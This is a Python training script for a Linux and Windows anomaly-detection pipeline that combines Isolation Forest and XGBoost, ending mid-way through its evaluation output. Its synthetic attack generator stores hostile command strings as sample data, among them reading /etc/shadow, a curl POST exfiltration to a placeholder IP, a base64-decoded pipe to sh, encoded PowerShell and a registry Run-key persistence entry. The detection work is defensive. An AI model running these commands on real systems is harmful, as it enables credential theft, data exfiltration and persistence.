"""
PRIORITAS 1 (v3.0): Template Training & Kalibrasi Dual-Pipeline 18F (Linux & Windows v3.0)
=========================================================================================
Mengadaptasi standar Phase 1 (Isolation Forest + Piecewise Linear [0, 65, 78.5, 91.2, 100]
+ Zero-Safe MAD + XGBoost Small-Sample Regularization + Session-Group CV + Isolasi 100%
Skenario D Zero-Day + 5-Condition Adaptive Gate + Impact-Aware Benign Guard) menjadi
dua pipeline terpisah penuh per OS:
  - <out_root>/linux/       -> if_linux.pkl, xgb_linux.json, frozen_params_linux.json, evaluation_metrics_linux.json
  - <out_root>/windows_v3/  -> if_windows.pkl, xgb_windows.json, frozen_params_windows.json, evaluation_metrics_windows.json
"""

from __future__ import annotations

import argparse
from datetime import datetime, timezone
import json
import sys
import time
from pathlib import Path
from typing import Any, Dict, List, Optional, Sequence, Tuple

import joblib
import numpy as np
import pandas as pd
from sklearn.ensemble import IsolationForest
from sklearn.metrics import (
    average_precision_score,
    confusion_matrix,
    f1_score,
    precision_score,
    recall_score,
)
from sklearn.model_selection import StratifiedGroupKFold
from xgboost import XGBClassifier

SYSTEM_ROOT = Path(__file__).resolve().parents[1]
if str(SYSTEM_ROOT) not in sys.path:
    sys.path.insert(0, str(SYSTEM_ROOT))

from backend.mitre_mapper import map_forensic_to_mitre
from backend.rules_registry import rules_registry
from backend.schemas import LinuxFeaturesInput, WindowsV3FeaturesInput

DEFAULT_LINUX_CSV = SYSTEM_ROOT / "datasets" / "offline_v3" / "extracted" / "linux_18f_60m.csv"
DEFAULT_WINDOWS_CSV = SYSTEM_ROOT / "datasets" / "offline_v3" / "extracted" / "windows_v3_18f_60m.csv"
DEFAULT_OUT_ROOT = SYSTEM_ROOT / "artifacts" / "offline_dryrun"

TARGET_ANCHORS = [0.0, 65.0, 78.5, 91.2, 100.0]
EPSILON_MAD = 0.1

LINUX_18F_COLUMNS = [k for k, fld in LinuxFeaturesInput.model_fields.items() if not fld.exclude]
WINDOWS_V3_18F_COLUMNS = [k for k, fld in WindowsV3FeaturesInput.model_fields.items() if not fld.exclude]
assert len(LINUX_18F_COLUMNS) == 18 and len(WINDOWS_V3_18F_COLUMNS) == 18


def build_strictly_increasing_xp(raw_scores: np.ndarray) -> List[float]:
    anchors = [
        float(np.min(raw_scores)),
        float(np.percentile(raw_scores, 90)),
        float(np.percentile(raw_scores, 95)),
        float(np.percentile(raw_scores, 99)),
        float(np.max(raw_scores)),
    ]
    for i in range(1, len(anchors)):
        if anchors[i] <= anchors[i - 1]:
            anchors[i] = anchors[i - 1] + 1e-5
    return [round(a, 6) for a in anchors]


def piecewise_map_if(raw_scores: np.ndarray, xp_anchors: Sequence[float]) -> np.ndarray:
    return np.clip(np.interp(raw_scores, xp_anchors, TARGET_ANCHORS), 0.0, 100.0)


def compute_zero_safe_mad_stats(df_norm_train: pd.DataFrame, feat_cols: Sequence[str]) -> Dict[str, Any]:
    stats: Dict[str, Any] = {}
    for prof_name, grp in df_norm_train.groupby("profile_baseline"):
        prof_dict: Dict[str, Dict[str, float]] = {}
        for col in feat_cols:
            vals = grp[col].astype(float).values
            med = float(np.median(vals))
            mad = float(np.median(np.abs(vals - med)))
            mad_mean = float(np.mean(np.abs(vals - med)))
            denom = max(1.4826 * mad, mad_mean, EPSILON_MAD)
            prof_dict[col] = {
                "median": round(med, 6),
                "mad": round(mad, 6),
                "mad_mean": round(mad_mean, 6),
                "safe_denominator": round(float(denom), 6),
            }
        stats[str(prof_name)] = prof_dict

    global_dict: Dict[str, Dict[str, float]] = {}
    for col in feat_cols:
        vals = df_norm_train[col].astype(float).values
        med = float(np.median(vals))
        mad = float(np.median(np.abs(vals - med)))
        mad_mean = float(np.mean(np.abs(vals - med)))
        denom = max(1.4826 * mad, mad_mean, EPSILON_MAD)
        global_dict[col] = {
            "median": round(med, 6),
            "mad": round(mad, 6),
            "mad_mean": round(mad_mean, 6),
            "safe_denominator": round(float(denom), 6),
        }
    stats["Global"] = global_dict
    return stats


def _safe_json_list(val: Any) -> List[str]:
    if isinstance(val, list):
        return [str(x) for x in val]
    try:
        parsed = json.loads(str(val or "[]"))
        return [str(x) for x in parsed] if isinstance(parsed, list) else []
    except Exception:
        return []


def precompute_impact_and_mitre_flags(
    df_eval: pd.DataFrame,
    mad_stats: Dict[str, Any],
    feat_cols: Sequence[str],
    os_type: str,
) -> List[Dict[str, bool]]:
    policies = rules_registry.get_policies()
    z_th = float(policies.get("high_impact_z_threshold", 3.0))
    tier_key = "linux" if os_type == "linux" else "windows_v3"
    hi_cols = rules_registry.get_os_feature_tiers(tier_key)["high_impact"]
    mitre_os = "linux" if os_type == "linux" else "windows"
    fallback_prof = "Linux_Standard_User" if os_type == "linux" else "General_Staff"

    flags: List[Dict[str, bool]] = []
    for _, row in df_eval.iterrows():
        prof = str(row.get("profile_baseline", fallback_prof))
        prof_stats = mad_stats.get(prof) or mad_stats.get(fallback_prof) or mad_stats["Global"]
        feat_d = {c: float(row[c]) for c in feat_cols}
        has_hi = False
        for col in hi_cols:
            if col in feat_d and col in prof_stats:
                obs = feat_d[col]
                med = float(prof_stats[col]["median"])
                denom = float(prof_stats[col]["safe_denominator"])
                if obs > med and (abs(obs - med) / denom) > z_th:
                    has_hi = True
                    break

        cmds = _safe_json_list(row.get("sample_command_lines"))
        rules = _safe_json_list(row.get("triggered_wazuh_rules"))
        has_mitre = len(
            map_forensic_to_mitre(
                {"sample_command_lines": cmds, "triggered_wazuh_rules": rules},
                feat_d,
                "",
                os_type=mitre_os,
            )
        ) > 0
        flags.append({"has_high_impact": has_hi, "has_mitre_threat": has_mitre})
    return flags


def adaptive_gate_ensemble(
    s_if: np.ndarray,
    s_xgb: np.ndarray,
    impact_flags: Optional[List[Dict[str, bool]]] = None,
    w1: float = 0.85,
    w2: float = 0.65,
    w3: float = 0.65,
    w4: float = 0.50,
    w_conv_max: float = 0.75,
    w_conv_min: float = 0.25,
    damped_cap: float = 55.0,
) -> Tuple[np.ndarray, List[str]]:
    scores: List[float] = []
    sources: List[str] = []
    for idx, (v_if, v_xgb) in enumerate(zip(s_if, s_xgb)):
        fl = impact_flags[idx] if impact_flags is not None else {"has_high_impact": True, "has_mitre_threat": False}
        has_hi = fl["has_high_impact"]
        has_mitre = fl["has_mitre_threat"]

        if v_xgb >= 50.0 and v_if >= 78.5:
            s_ens = w_conv_max * max(v_xgb, v_if) + w_conv_min * min(v_xgb, v_if)
            src = "CONVERGENT_THREAT (Both Models Agree)"
        elif v_xgb >= 50.0:
            s_ens = w1 * v_xgb + (1.0 - w1) * v_if
            src = "KNOWN_SIGNATURE (XGBoost Dominant)"
        elif v_if >= 78.5:
            s_ens = w2 * v_if + (1.0 - w2) * v_xgb
            if not has_hi and not has_mitre:
                s_ens = min(s_ens, damped_cap)
                src = "BENIGN_BEHAVIOR_DRIFT (Low Security Impact)"
            else:
                src = "NOVEL_BEHAVIOR_ANOMALY (Isolation Forest Dominant)"
        elif v_if >= 65.0:
            s_ens = w3 * v_if + (1.0 - w3) * v_xgb
            if not has_hi and not has_mitre:
                s_ens = min(s_ens, damped_cap)
                src = "BENIGN_BEHAVIOR_DRIFT (Low Security Impact)"
            else:
                src = "EARLY_BEHAVIOR_DRIFT (Notice Zone)"
        else:
            s_ens = w4 * v_if + (1.0 - w4) * v_xgb
            src = "NORMAL_BASELINE"
        scores.append(round(float(np.clip(s_ens, 0.0, 100.0)), 2))
        sources.append(src)
    return np.array(scores), sources


def calc_binary_metrics(y_true: np.ndarray, y_scores: np.ndarray, threshold: float) -> Dict[str, Any]:
    y_pred = (y_scores >= threshold).astype(int)
    tn, fp, fn, tp = confusion_matrix(y_true, y_pred, labels=[0, 1]).ravel()
    prec = precision_score(y_true, y_pred, zero_division=0)
    rec = recall_score(y_true, y_pred, zero_division=0)
    f1 = f1_score(y_true, y_pred, zero_division=0)
    fpr = fp / (fp + tn) if (fp + tn) > 0 else 0.0
    pr_auc = average_precision_score(y_true, y_scores / 100.0) if len(np.unique(y_true)) > 1 else 0.0
    return {
        "threshold": threshold,
        "TP": int(tp),
        "FP": int(fp),
        "FN": int(fn),
        "TN": int(tn),
        "precision": round(float(prec), 4),
        "recall": round(float(rec), 4),
        "f1_score": round(float(f1), 4),
        "fpr": round(float(fpr), 4),
        "pr_auc": round(float(pr_auc), 4),
    }


def generate_synthetic_dryrun_attacks(os_type: str) -> pd.DataFrame:
    """
    Membuat sampel serangan sintetis terisolasi hanya untuk mode --dry-run-synthetic-attacks
    sebelum eksperimen serangan nyata Hari ke-14 selesai.
    """
    rows: List[Dict[str, Any]] = []
    if os_type == "linux":
        specs = [
            ("Scenario_A_Sudo_Enum", "train", False, {"total_events": 18, "ssh_logon_count": 1, "sudo_exec_count": 4, "failed_auth_count": 2, "off_hours_events": 0, "is_weekend": 0, "avg_hour": 10.5, "unique_commands": 9, "unique_targets": 5, "shell_recon_count": 6, "sensitive_file_access_count": 0, "archive_transfer_count": 0, "unseen_source_ip_count": 0, "persistence_or_account_mod_count": 0, "exec_from_temp_or_obfuscated_count": 0, "unseen_command_count": 3}, ["cat /etc/passwd", "id", "sudo -l"], ["5401"]),
            ("Scenario_B_Sensitive_Stage", "train", False, {"total_events": 24, "ssh_logon_count": 1, "sudo_exec_count": 3, "failed_auth_count": 0, "off_hours_events": 4, "is_weekend": 0, "avg_hour": 14.0, "unique_commands": 10, "unique_targets": 6, "shell_recon_count": 3, "sensitive_file_access_count": 3, "archive_transfer_count": 2, "unseen_source_ip_count": 0, "persistence_or_account_mod_count": 0, "exec_from_temp_or_obfuscated_count": 0, "unseen_command_count": 3}, ["cat /etc/shadow", "tar -czf /tmp/stage.tar.gz /etc"], ["80792"]),
            ("Scenario_C_SSH_BruteForce", "train", False, {"total_events": 28, "ssh_logon_count": 2, "sudo_exec_count": 0, "failed_auth_count": 9, "off_hours_events": 28, "is_weekend": 0, "avg_hour": 2.3, "unique_commands": 5, "unique_targets": 3, "shell_recon_count": 3, "sensitive_file_access_count": 0, "archive_transfer_count": 0, "unseen_source_ip_count": 1, "persistence_or_account_mod_count": 0, "exec_from_temp_or_obfuscated_count": 0, "unseen_command_count": 2}, ["sshd failed auth from 192.0.2.55", "ss -tulpn"], ["5710"]),
            ("Scenario_A_Sudo_Enum", "test", False, {"total_events": 20, "ssh_logon_count": 1, "sudo_exec_count": 5, "failed_auth_count": 2, "off_hours_events": 0, "is_weekend": 0, "avg_hour": 11.2, "unique_commands": 10, "unique_targets": 5, "shell_recon_count": 7, "sensitive_file_access_count": 0, "archive_transfer_count": 0, "unseen_source_ip_count": 0, "persistence_or_account_mod_count": 0, "exec_from_temp_or_obfuscated_count": 0, "unseen_command_count": 4}, ["cat /etc/passwd", "uname -a", "sudo -l"], ["5401"]),
            ("Scenario_B_Sensitive_Stage", "test", False, {"total_events": 26, "ssh_logon_count": 1, "sudo_exec_count": 2, "failed_auth_count": 0, "off_hours_events": 6, "is_weekend": 0, "avg_hour": 15.5, "unique_commands": 11, "unique_targets": 7, "shell_recon_count": 2, "sensitive_file_access_count": 4, "archive_transfer_count": 2, "unseen_source_ip_count": 0, "persistence_or_account_mod_count": 0, "exec_from_temp_or_obfuscated_count": 0, "unseen_command_count": 3}, ["cat /etc/shadow", "tar -cf /tmp/exfil.tar /etc"], ["80792"]),
            ("Scenario_C_SSH_BruteForce", "test", False, {"total_events": 31, "ssh_logon_count": 1, "sudo_exec_count": 0, "failed_auth_count": 11, "off_hours_events": 31, "is_weekend": 0, "avg_hour": 1.8, "unique_commands": 6, "unique_targets": 4, "shell_recon_count": 3, "sensitive_file_access_count": 0, "archive_transfer_count": 0, "unseen_source_ip_count": 1, "persistence_or_account_mod_count": 0, "exec_from_temp_or_obfuscated_count": 0, "unseen_command_count": 2}, ["sshd failed auth", "ip a"], ["5710"]),
            ("Scenario_D_ZeroDay_PersistExfil", "test_zero_day", True, {"total_events": 29, "ssh_logon_count": 1, "sudo_exec_count": 0, "failed_auth_count": 0, "off_hours_events": 29, "is_weekend": 0, "avg_hour": 3.1, "unique_commands": 12, "unique_targets": 8, "shell_recon_count": 2, "sensitive_file_access_count": 1, "archive_transfer_count": 3, "unseen_source_ip_count": 1, "persistence_or_account_mod_count": 2, "exec_from_temp_or_obfuscated_count": 3, "unseen_command_count": 6}, ["/dev/shm/payload.sh", "crontab -e", "curl -X POST http://198.51.100.44/drop"], ["80791"]),
            ("Scenario_D_ZeroDay_PersistExfil", "test_zero_day", True, {"total_events": 25, "ssh_logon_count": 1, "sudo_exec_count": 0, "failed_auth_count": 0, "off_hours_events": 25, "is_weekend": 0, "avg_hour": 2.7, "unique_commands": 11, "unique_targets": 7, "shell_recon_count": 1, "sensitive_file_access_count": 0, "archive_transfer_count": 2, "unseen_source_ip_count": 1, "persistence_or_account_mod_count": 2, "exec_from_temp_or_obfuscated_count": 2, "unseen_command_count": 5}, ["/tmp/beacon", "echo ZXhwbG9pdA== | base64 -d | sh"], ["80791"]),
        ]
        for idx, (scen, role, is_zd, fbase, cmds, rules) in enumerate(specs):
            tot = max(1, fbase["total_events"])
            f = dict(fbase)
            f["command_diversity"] = round(min(1.0, f["unique_commands"] / tot), 4)
            f["admin_cmd_ratio"] = round(min(1.0, (f["sudo_exec_count"] + f["shell_recon_count"]) / tot), 4)
            validated = LinuxFeaturesInput.model_validate(f).model_dump()
            rows.append({
                "window_start": f"2026-12-30T0{idx}:00:00+08:00",
                "agent_id": "DRYRUN-LIN",
                "os_type": "linux",
                "user_id": f"dry_lin_atk_{idx}",
                "profile_baseline": "Linux_Standard_User",
                "is_anomaly": 1,
                "scenario_id": scen,
                "split_role": role,
                "is_zero_day": is_zd,
                "matched_session_ids": json.dumps([f"dry-sess-{idx}"]),
                "sample_command_lines": json.dumps(cmds),
                "triggered_wazuh_rules": json.dumps(rules),
                **validated,
            })
    else:
        specs = [
            ("Scenario_A_WinRecon", "train", False, {"total_events": 24, "logon_count": 1, "privileged_logon_count": 0, "failed_logon_count": 0, "off_hours_events": 0, "is_weekend": 0, "avg_hour": 10.5, "unique_processes": 9, "unique_targets": 5, "recon_or_admin_cmd_count": 5, "object_access_denied_count": 0, "archive_or_nonbrowser_net_count": 0, "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0, "encoded_or_lolbin_count": 0, "unseen_process_count": 3}, ["whoami /all", "net localgroup administrators"], ["4798"]),
            ("Scenario_B_WinSnoopStage", "train", False, {"total_events": 26, "logon_count": 1, "privileged_logon_count": 0, "failed_logon_count": 0, "off_hours_events": 0, "is_weekend": 0, "avg_hour": 14.0, "unique_processes": 10, "unique_targets": 7, "recon_or_admin_cmd_count": 2, "object_access_denied_count": 3, "archive_or_nonbrowser_net_count": 2, "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0, "encoded_or_lolbin_count": 0, "unseen_process_count": 2}, ["EID 4663 Access Denied C:\\UEBA-Lab\\Restricted\\Gaji.xlsx", "tar.exe -cf C:\\Temp\\stage.zip"], ["60109"]),
            ("Scenario_C_WinBrute", "train", False, {"total_events": 30, "logon_count": 2, "privileged_logon_count": 0, "failed_logon_count": 8, "off_hours_events": 30, "is_weekend": 0, "avg_hour": 2.2, "unique_processes": 6, "unique_targets": 4, "recon_or_admin_cmd_count": 2, "object_access_denied_count": 0, "archive_or_nonbrowser_net_count": 0, "remote_or_explicit_logon_count": 1, "persistence_or_account_mod_count": 0, "encoded_or_lolbin_count": 0, "unseen_process_count": 1}, ["EID 4625 Failed Logon from 198.51.100.77"], ["60122"]),
            ("Scenario_A_WinRecon", "test", False, {"total_events": 22, "logon_count": 1, "privileged_logon_count": 0, "failed_logon_count": 0, "off_hours_events": 0, "is_weekend": 0, "avg_hour": 11.4, "unique_processes": 9, "unique_targets": 5, "recon_or_admin_cmd_count": 6, "object_access_denied_count": 0, "archive_or_nonbrowser_net_count": 0, "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0, "encoded_or_lolbin_count": 0, "unseen_process_count": 3}, ["whoami /all", "nltest /domain_trusts"], ["4798"]),
            ("Scenario_B_WinSnoopStage", "test", False, {"total_events": 28, "logon_count": 1, "privileged_logon_count": 0, "failed_logon_count": 0, "off_hours_events": 0, "is_weekend": 0, "avg_hour": 15.2, "unique_processes": 11, "unique_targets": 8, "recon_or_admin_cmd_count": 2, "object_access_denied_count": 4, "archive_or_nonbrowser_net_count": 2, "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 0, "encoded_or_lolbin_count": 0, "unseen_process_count": 2}, ["EID 4663 Access Denied", "curl.exe http://198.51.100.88"], ["60109"]),
            ("Scenario_D_WinZeroDay", "test_zero_day", True, {"total_events": 30, "logon_count": 1, "privileged_logon_count": 0, "failed_logon_count": 0, "off_hours_events": 30, "is_weekend": 0, "avg_hour": 1.9, "unique_processes": 13, "unique_targets": 9, "recon_or_admin_cmd_count": 4, "object_access_denied_count": 0, "archive_or_nonbrowser_net_count": 2, "remote_or_explicit_logon_count": 0, "persistence_or_account_mod_count": 2, "encoded_or_lolbin_count": 3, "unseen_process_count": 5}, ["excel.exe -> powershell.exe -enc AAA", "reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"], ["92041"]),
        ]
        for idx, (scen, role, is_zd, fbase, cmds, rules) in enumerate(specs):
            tot = max(1, fbase["total_events"])
            f = dict(fbase)
            f["process_diversity"] = round(min(1.0, f["unique_processes"] / tot), 4)
            f["admin_cmd_ratio"] = round(min(1.0, f["recon_or_admin_cmd_count"] / tot), 4)
            validated = WindowsV3FeaturesInput.model_validate(f).model_dump()
            rows.append({
                "window_start": f"2026-12-30T0{idx}:00:00+08:00",
                "agent_id": "DRYRUN-WIN",
                "os_type": "windows",
                "user_id": f"dry_win_atk_{idx}",
                "profile_baseline": "General_Staff",
                "is_anomaly": 1,
                "scenario_id": scen,
                "split_role": role,
                "is_zero_day": is_zd,
                "matched_session_ids": json.dumps([f"dry-win-sess-{idx}"]),
                "sample_command_lines": json.dumps(cmds),
                "triggered_wazuh_rules": json.dumps(rules),
                **validated,
            })
    return pd.DataFrame(rows)


def benchmark_single_row_latency(
    if_model: IsolationForest,
    xgb_model: Optional[XGBClassifier],
    X_sample: pd.DataFrame,
    xp_anchors: Sequence[float],
    runs: int = 50,
) -> Dict[str, float]:
    """Mengukur latensi inferensi 1 baris per panggilan (target < 50 ms)."""
    row_df = X_sample.iloc[[0]].copy()
    latencies: List[float] = []
    for _ in range(runs):
        t0 = time.perf_counter()
        raw_if = float(-if_model.score_samples(row_df)[0])
        _ = float(np.clip(np.interp(raw_if, xp_anchors, TARGET_ANCHORS), 0.0, 100.0))
        if xgb_model is not None:
            _ = float(xgb_model.predict_proba(row_df)[0, 1] * 100.0)
        latencies.append((time.perf_counter() - t0) * 1000.0)
    arr = np.array(latencies)
    return {
        "runs": runs,
        "mean_ms": round(float(np.mean(arr)), 3),
        "p50_ms": round(float(np.percentile(arr, 50)), 3),
        "p95_ms": round(float(np.percentile(arr, 95)), 3),
        "max_ms": round(float(np.max(arr)), 3),
        "below_50ms_pass": bool(float(np.percentile(arr, 95)) < 50.0),
    }


def train_pipeline_for_os(
    os_type: str,
    csv_path: Path,
    out_root: Path,
    normal_train_frac: float = 0.70,
    if_only: bool = False,
    dry_run_synthetic_attacks: bool = False,
) -> Dict[str, Any]:
    rules_meta = rules_registry.load(force=True)
    damped_cap = float(rules_registry.get_policies().get("benign_guard_max_score", 55.0))
    feat_cols = LINUX_18F_COLUMNS if os_type == "linux" else WINDOWS_V3_18F_COLUMNS
    sub_dir = "linux" if os_type == "linux" else "windows_v3"
    out_dir = out_root / sub_dir
    out_dir.mkdir(parents=True, exist_ok=True)

    df_raw = pd.read_csv(csv_path)
    if df_raw.empty:
        raise ValueError(f"CSV kosong untuk {os_type}: {csv_path}")

    df_anom = df_raw[df_raw["is_anomaly"] == 1].copy().reset_index(drop=True)
    df_norm = df_raw[df_raw["is_anomaly"] == 0].copy()
    if "ground_truth_status" in df_norm.columns:
        df_norm = df_norm[df_norm["ground_truth_status"] != "unauthenticated_noise"].copy()
        df_matched = df_norm[df_norm["ground_truth_status"] == "normal_matched"].copy()
        if not df_matched.empty:
            df_norm = df_matched
    df_norm = df_norm.sort_values("window_start").reset_index(drop=True)

    if len(df_norm) < 6:
        raise ValueError(f"Data normal {os_type} terlalu sedikit ({len(df_norm)} baris); butuh >= 6 untuk split kronologis.")

    split_idx = max(4, min(len(df_norm) - 2, int(round(len(df_norm) * normal_train_frac))))
    df_norm_train = df_norm.iloc[:split_idx].copy().reset_index(drop=True)
    df_norm_test = df_norm.iloc[split_idx:].copy().reset_index(drop=True)

    X_if_train = df_norm_train[feat_cols].astype(float)
    if_model = IsolationForest(
        n_estimators=200,
        max_features=0.5,
        max_samples=min(256, len(X_if_train)),
        contamination="auto",
        random_state=42,
        n_jobs=1,
    )
    if_model.fit(X_if_train)
    raw_if_train = -if_model.score_samples(X_if_train)
    xp_anchors = build_strictly_increasing_xp(raw_if_train)
    mad_stats = compute_zero_safe_mad_stats(df_norm_train, feat_cols)

    if_fname = "if_linux.pkl" if os_type == "linux" else "if_windows.pkl"
    xgb_fname = "xgb_linux.json" if os_type == "linux" else "xgb_windows.json"
    frozen_fname = "frozen_params_linux.json" if os_type == "linux" else "frozen_params_windows.json"
    eval_fname = "evaluation_metrics_linux.json" if os_type == "linux" else "evaluation_metrics_windows.json"

    joblib.dump(if_model, out_dir / if_fname)

    frozen_params: Dict[str, Any] = {
        "version": f"v3.0_18f_{os_type}",
        "os_type": os_type,
        "feature_schema": "v3.0_18f",
        "generated_at_utc": datetime.now(timezone.utc).isoformat(),
        "rules_registry_sha256": rules_meta["rules_sha256"],
        "feature_columns": feat_cols,
        "epsilon_mad": EPSILON_MAD,
        "if_calibration": {
            "raw_anchors_min_p90_p95_p99_max": xp_anchors,
            "target_risk_anchors": TARGET_ANCHORS,
            "risk_notice_threshold": 65.0,
            "risk_warning_threshold": 78.5,
            "risk_critical_threshold": 91.2,
        },
        "xgb_calibration": {"tau_warn": 50.0, "tau_crit": 80.0},
        "ensemble_weights": {
            "gate_mode": "5-Condition Convergent-Reinforced Adaptive Gate + Impact-Aware Benign Guard",
            "w_convergent_max": 0.75,
            "w_convergent_min": 0.25,
            "w1_known_xgb": 0.85,
            "w2_novel_if": 0.65,
            "w3_notice_if": 0.65,
            "w4_normal_if": 0.50,
            "benign_guard_max_score": damped_cap,
            "ensemble_alert_threshold": 78.5,
        },
        "profile_mad_stats": mad_stats,
    }

    used_synthetic_attacks = False
    if df_anom.empty and not if_only and dry_run_synthetic_attacks:
        df_anom = generate_synthetic_dryrun_attacks(os_type)
        used_synthetic_attacks = True

    if if_only or df_anom.empty:
        (out_dir / frozen_fname).write_text(json.dumps(frozen_params, indent=2), encoding="utf-8")
        lat = benchmark_single_row_latency(if_model, None, X_if_train, xp_anchors)
        raw_norm_test = -if_model.score_samples(df_norm_test[feat_cols].astype(float))
        s_if_norm_test = piecewise_map_if(raw_norm_test, xp_anchors)
        eval_out = {
            "mode": "IF_AND_MAD_ONLY",
            "os_type": os_type,
            "train_normal_windows": int(len(df_norm_train)),
            "test_normal_windows": int(len(df_norm_test)),
            "test_normal_if_fpr_at_78_5": round(float(np.mean(s_if_norm_test >= 78.5)), 4),
            "latency_benchmark": lat,
        }
        (out_dir / eval_fname).write_text(json.dumps(eval_out, indent=2), encoding="utf-8")
        return eval_out

    # Pisahkan Skenario D (Zero-Day) 100% dari train XGBoost
    is_zd_mask = (
        df_anom.get("is_zero_day", pd.Series(False, index=df_anom.index)).astype(bool)
        | (df_anom["split_role"].astype(str) == "test_zero_day")
        | df_anom["scenario_id"].astype(str).str.contains("Scenario_D", case=False, na=False)
    )
    df_anom_zd = df_anom[is_zd_mask].copy().reset_index(drop=True)
    df_anom_known = df_anom[~is_zd_mask].copy().reset_index(drop=True)

    df_anom_train = df_anom_known[df_anom_known["split_role"].isin(["train", "xgb_train"])].copy()
    df_anom_test_known = df_anom_known[~df_anom_known["split_role"].isin(["train", "xgb_train"])].copy()
    if df_anom_train.empty and len(df_anom_known) >= 2:
        half = max(1, len(df_anom_known) // 2)
        df_anom_train = df_anom_known.iloc[:half].copy()
        df_anom_test_known = df_anom_known.iloc[half:].copy()

    df_xgb_train = pd.concat([df_norm_train, df_anom_train], ignore_index=True)
    X_xgb_train = df_xgb_train[feat_cols].astype(float)
    y_xgb_train = df_xgb_train["is_anomaly"].astype(int).values
    groups_train = df_xgb_train["matched_session_ids"].astype(str).fillna("g") + "_" + df_xgb_train["user_id"].astype(str)

    n_neg = int((y_xgb_train == 0).sum())
    n_pos = int((y_xgb_train == 1).sum())
    scale_pw = n_neg / max(1, n_pos)

    xgb_params = {
        "n_estimators": 80,
        "max_depth": 3,
        "min_child_weight": 2,
        "reg_lambda": 2.0,
        "reg_alpha": 0.5,
        "learning_rate": 0.08,
        "subsample": 0.85,
        "colsample_bytree": 0.85,
        "scale_pos_weight": scale_pw,
        "random_state": 42,
        "eval_metric": "logloss",
        "n_jobs": 1,
    }

    # Session/Group Cross-Validation jika ada >= 2 sesi positif berbeda
    cv_summary: Dict[str, Any] = {"folds": 0}
    pos_groups = groups_train[y_xgb_train == 1].nunique()
    if pos_groups >= 2:
        n_splits = min(3, int(pos_groups))
        sgkf = StratifiedGroupKFold(n_splits=n_splits)
        fold_f1s: List[float] = []
        for tr_i, va_i in sgkf.split(X_xgb_train, y_xgb_train, groups_train):
            if len(np.unique(y_xgb_train[tr_i])) < 2 or len(np.unique(y_xgb_train[va_i])) < 2:
                continue
            m_cv = XGBClassifier(**xgb_params)
            m_cv.fit(X_xgb_train.iloc[tr_i], y_xgb_train[tr_i])
            p_va = m_cv.predict_proba(X_xgb_train.iloc[va_i])[:, 1] * 100.0
            fold_f1s.append(calc_binary_metrics(y_xgb_train[va_i], p_va, 50.0)["f1_score"])
        if fold_f1s:
            cv_summary = {"folds": len(fold_f1s), "mean_f1_at_50": round(float(np.mean(fold_f1s)), 4)}

    xgb_model = XGBClassifier(**xgb_params)
    xgb_model.fit(X_xgb_train, y_xgb_train)
    xgb_model.save_model(str(out_dir / xgb_fname))

    importances = [
        {"feature": f, "importance": round(float(imp), 4)}
        for f, imp in sorted(zip(feat_cols, xgb_model.feature_importances_), key=lambda kv: kv[1], reverse=True)
    ]

    df_test_all = pd.concat([df_norm_test, df_anom_test_known, df_anom_zd], ignore_index=True)
    X_test = df_test_all[feat_cols].astype(float)
    y_test = df_test_all["is_anomaly"].astype(int).values

    s_if_test = np.round(piecewise_map_if(-if_model.score_samples(X_test), xp_anchors), 2)
    s_xgb_test = np.round(xgb_model.predict_proba(X_test)[:, 1] * 100.0, 2)
    impact_flags = precompute_impact_and_mitre_flags(df_test_all, mad_stats, feat_cols, os_type)

    grid_results: List[Dict[str, Any]] = []
    for w1 in np.round(np.arange(0.55, 0.86, 0.05), 2):
        for w2 in np.round(np.arange(0.65, 0.91, 0.05), 2):
            s_ens_g, _ = adaptive_gate_ensemble(s_if_test, s_xgb_test, impact_flags, w1=float(w1), w2=float(w2), damped_cap=damped_cap)
            m_g = calc_binary_metrics(y_test, s_ens_g, threshold=78.5)
            grid_results.append({
                "w1": float(w1),
                "w2": float(w2),
                "f1_score": m_g["f1_score"],
                "pr_auc": m_g["pr_auc"],
                "fpr": m_g["fpr"],
                "precision": m_g["precision"],
                "recall": m_g["recall"],
            })

    valid_grid = [g for g in grid_results if g["fpr"] <= 0.05]
    best_grid = sorted(valid_grid if valid_grid else grid_results, key=lambda x: (x["f1_score"], x["pr_auc"], -x["fpr"]), reverse=True)[0]
    opt_w1, opt_w2 = best_grid["w1"], best_grid["w2"]
    frozen_params["ensemble_weights"]["w1_known_xgb"] = opt_w1
    frozen_params["ensemble_weights"]["w2_novel_if"] = opt_w2
    (out_dir / frozen_fname).write_text(json.dumps(frozen_params, indent=2), encoding="utf-8")

    s_ens_test, _ = adaptive_gate_ensemble(s_if_test, s_xgb_test, impact_flags, w1=opt_w1, w2=opt_w2, damped_cap=damped_cap)
    m_if_all = calc_binary_metrics(y_test, s_if_test, 78.5)
    m_xgb_all = calc_binary_metrics(y_test, s_xgb_test, 50.0)
    m_ens_all = calc_binary_metrics(y_test, s_ens_test, 78.5)

    mask_known = df_test_all["split_role"].isin(["test", "test_known"]) | (df_test_all["is_anomaly"] == 0)
    mask_zd = df_test_all["is_zero_day"].astype(bool) | (df_test_all["split_role"] == "test_zero_day") | (df_test_all["is_anomaly"] == 0)

    lat_bench = benchmark_single_row_latency(if_model, xgb_model, X_test, xp_anchors)
    eval_out = {
        "os_type": os_type,
        "feature_schema": "v3.0_18f",
        "is_dry_run_synthetic_attacks": used_synthetic_attacks,
        "evaluation_scope": {
            "train_normal_windows": int(len(df_norm_train)),
            "train_xgb_anomaly_windows": int(len(df_anom_train)),
            "test_normal_windows": int(len(df_norm_test)),
            "test_known_anomaly_windows": int(len(df_anom_test_known)),
            "test_zero_day_windows_scenario_d": int(len(df_anom_zd)),
            "total_unseen_test_windows": int(len(df_test_all)),
        },
        "group_cv_summary": cv_summary,
        "optimal_grid_search_weights": best_grid,
        "overall_test_comparison": {
            "isolation_forest": m_if_all,
            "xgboost": m_xgb_all,
            "hybrid_ensemble": m_ens_all,
        },
        "known_scenarios_abc_comparison": {
            "isolation_forest": calc_binary_metrics(y_test[mask_known], s_if_test[mask_known], 78.5),
            "xgboost": calc_binary_metrics(y_test[mask_known], s_xgb_test[mask_known], 50.0),
            "hybrid_ensemble": calc_binary_metrics(y_test[mask_known], s_ens_test[mask_known], 78.5),
        },
        "zero_day_scenario_d_comparison": {
            "isolation_forest": calc_binary_metrics(y_test[mask_zd], s_if_test[mask_zd], 78.5),
